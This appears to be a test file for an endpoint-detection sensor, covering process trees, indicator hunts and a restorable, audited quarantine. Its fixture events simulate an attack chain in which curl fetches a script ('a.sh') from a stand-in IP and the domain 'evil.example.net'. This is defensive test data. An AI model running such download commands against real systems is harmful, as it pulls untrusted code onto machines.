// WS-H item 62: process tree, hunt and restorable quarantine on stored endpoint events.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { existsSync, mkdirSync, readFileSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { hunt, processTree, Quarantine } from '../src/sensor/investigate.ts';
import { toEngineEvent } from '../src/sensor/link.ts';
import { withEngine } from './helpers.ts';
import { H } from './sensor-fixtures.ts';

const proc = (pid: number, ppid: number, exe: string, cmdline: string, sha = H('d')) => ({ pid, ppid, exe, sha256: sha, signer: null, user: 'dev', cmdline, parent_chain: [] });

test('process tree, hunt by hash, domain, ip and command', async () => {
  await withEngine(async (e) => {
    const t = Date.now();
    const evs = [
      { event_id: 'a', observed_at_ms: t, process_start: proc(100, 1, '/bin/bash', 'bash -c run') },
      { event_id: 'b', observed_at_ms: t + 1, process_start: proc(200, 100, '/usr/bin/curl', 'curl http://198.51.100.7/a.sh', H('e')) },
      { event_id: 'c', observed_at_ms: t + 2, network_connect: { pid: 200, direction: 'outbound' as const, remote_ip: '198.51.100.7', remote_port: 80, protocol: 'tcp' as const, host: null, bytes_out: 10, bytes_in: 20 } },
      { event_id: 'd', observed_at_ms: t + 3, dns_query: { pid: 200, name: 'evil.example.net', qtype: 'A', answers: ['198.51.100.7'] } },
      { event_id: 'f', observed_at_ms: t + 4, file_activity: { pid: 200, op: 'create' as const, path: '/tmp/a.sh', new_path: null, sha256: null, entropy: null } },
    ];
    for (const ev of evs) { const { hits, ...i } = toEngineEvent(ev as never); e.enqueue(i); }
    await e.flush();
    const tree = processTree(e.store.db, t - 1000);
    assert.equal(tree.length, 1);
    assert.equal(tree[0]!.pid, 100);
    const child = tree[0]!.children[0]!;
    assert.deepEqual([child.pid, child.network, child.dns, child.files], [200, 1, 1, 1]);
    assert.deepEqual(hunt(e.store.db, { kind: 'sha256', value: H('e') }, { from: t - 1000 }).map((h) => h.pid), [200]);
    assert.equal(hunt(e.store.db, { kind: 'domain', value: 'example.net' }, { from: t - 1000 }).length, 1);
    assert.equal(hunt(e.store.db, { kind: 'ip', value: '198.51.100.7' }, { from: t - 1000 }).length, 1);
    assert.equal(hunt(e.store.db, { kind: 'command', value: 'curl http' }, { from: t - 1000 }).length, 1);
    assert.equal(hunt(e.store.db, { kind: 'command', value: '100%' }, { from: t - 1000 }).length, 0, 'LIKE wildcards in the indicator are literal');
    assert.throws(() => hunt(e.store.db, { kind: 'sha256', value: 'zz' }, { from: 0 }), /64 hex/);
  });
});

test('quarantine: restorable with a reason and role, audited, never overwrites, detects tampering', async () => {
  await withEngine(async (e, dir) => {
    const q = new Quarantine({ db: e.store.db, dir: join(dir, 'quarantine'), deviceId: e.deviceId, audit: (a) => e.audit.append(a) });
    mkdirSync(join(dir, 'w'));
    const f = join(dir, 'w', 'bad.exe');
    writeFileSync(f, 'MZ-bad');
    assert.throws(() => q.quarantine(f, ' '), /reason/);
    const row = q.quarantine(f, 'ep.t1003.001 hit');
    assert.equal(existsSync(f), false);
    assert.equal(q.list().length, 1);
    assert.throws(() => q.restore(row.quarantine_id, { id: 'dev', role: 'developer' }, 'oops'), /responder or admin/);
    assert.throws(() => q.restore(row.quarantine_id, { id: 'r', role: 'responder' }, ''), /reason/);
    writeFileSync(f, 'other');
    assert.throws(() => q.restore(row.quarantine_id, { id: 'r', role: 'responder' }, 'false positive'), /already exists/);
    writeFileSync(f, 'x'); // keep file in place, then clear it
    const { rmSync } = await import('node:fs');
    rmSync(f);
    const r = q.restore(row.quarantine_id, { id: 'r', role: 'responder' }, 'false positive');
    assert.equal(readFileSync(f, 'utf8'), 'MZ-bad');
    assert.equal(r.restored_by, 'r');
    assert.throws(() => q.restore(row.quarantine_id, { id: 'r', role: 'responder' }, 'again'), /already restored/);
    const acts = (e.store.db.prepare('SELECT action FROM audit_log').all() as { action: string }[]).map((x) => x.action);
    assert.ok(acts.includes('quarantine.added') && acts.includes('quarantine.restored'));
    // tamper
    const g = join(dir, 'w', 'g.exe');
    writeFileSync(g, 'AAA');
    const row2 = q.quarantine(g, 'test');
    writeFileSync(join(dir, 'quarantine', `${row2.quarantine_id}.quarantined`), 'BBB');
    assert.throws(() => q.restore(row2.quarantine_id, { id: 'r', role: 'admin' }, 'restore'), /altered/);
  });
});
